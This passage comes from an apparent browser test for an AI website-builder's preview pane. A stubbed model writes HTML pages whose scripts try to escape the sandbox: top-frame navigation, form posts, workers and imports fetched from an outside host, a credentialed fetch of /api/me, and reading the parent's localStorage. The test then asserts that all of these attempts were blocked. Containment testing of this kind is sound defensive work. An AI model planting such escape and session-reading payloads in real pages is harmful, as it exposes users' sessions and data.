    go: `location.href = '${to}go'`, replace: `location.replace('${to}replace')`, refresh: `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${to}refresh">')`,
    form: `document.body.innerHTML = '<form method="post" action="${to}form"><input name="a"></form>'; document.forms[0].submit()`,
    frame: `document.body.insertAdjacentHTML('beforeend', '<iframe src="${to}frame"></iframe>')`, open: `window.open('${to}open')`, up: `parent.location.href = '${to}up'`, top: `top.location.href = '${to}top'`,
    link: `const a = document.createElement('a'); a.href = '${to}link'; document.body.append(a); a.click()`, css: `document.head.insertAdjacentHTML('beforeend', '<link rel="stylesheet" href="${to}css">')`,
    module: `import('${to}module.js')`, app: `fetch('/api/me', { credentials: 'include' }).then((r) => r.text()).then((t) => { document.title = t })`,
    worker: `new Worker(URL.createObjectURL(new Blob(["fetch('${to}worker')"])))`, storage: `document.title = parent.parent.localStorage.length`,
  };
  // Named in the HTML itself: read by the app before the frame has it, so nothing may be fetched then either.
  const literal = `<!doctype html><title>literal</title><body><p id="here">tried</p><img src="${to}l-img"><iframe src="${to}l-frame"></iframe><link rel="stylesheet" href="${to}l-css"><link rel="preload" as="image" href="${to}l-pre"><video src="${to}l-video" poster="${to}l-poster" autoplay></video><audio src="${to}l-audio" autoplay></audio><object data="${to}l-object"></object><embed src="${to}l-embed"><svg><image href="${to}l-svg"/></svg><input type="image" src="${to}l-input"><div style="background:url(${to}l-style)">x</div><script src="${to}l-script"></script><style>@import url(${to}l-import); p{background:url(${to}l-bg)}</style>`;
  const files = Object.fromEntries(Object.entries(tries).map(([name, code]) => [`${name}.html`, `<!doctype html><title>${name}</title><body><p id="here">tried</p><script>try { ${code} } catch (e) { document.title = 'refused' }</script>`]));
  const model = await startModel(answerTo(Object.entries({ ...files, 'literal.html': literal }).map(([path, content]) => ({ name: 'file_write', args: { path, content } }))));
  try {
    await start(page, model.url);
    const card = page.getByRole('region', { name: 'Website preview' });
    await expect(page.locator('[data-role="assistant"]').last()).toContainText('The website is ready.', { timeout: 90_000 });
    const asked: string[] = [];
    page.on('request', (r) => { if (/\/api\/me/.test(r.url())) asked.push(r.url()); });
    for (const name of [...Object.keys(tries), 'literal']) {
      await card.getByLabel('Page', { exact: true }).selectOption(`${name}.html`);
      await expect(card.locator('iframe')).toHaveAttribute('title', `Preview of ${name}.html`);
      await page.waitForTimeout(500);
    }
    expect(hits).toEqual([]);
    expect(asked).toEqual([]);
    expect(new URL(page.url()).port).not.toBe(String((outside.address() as AddressInfo).port));
  } finally {
    await model.close();
    outside.close();
  }
});
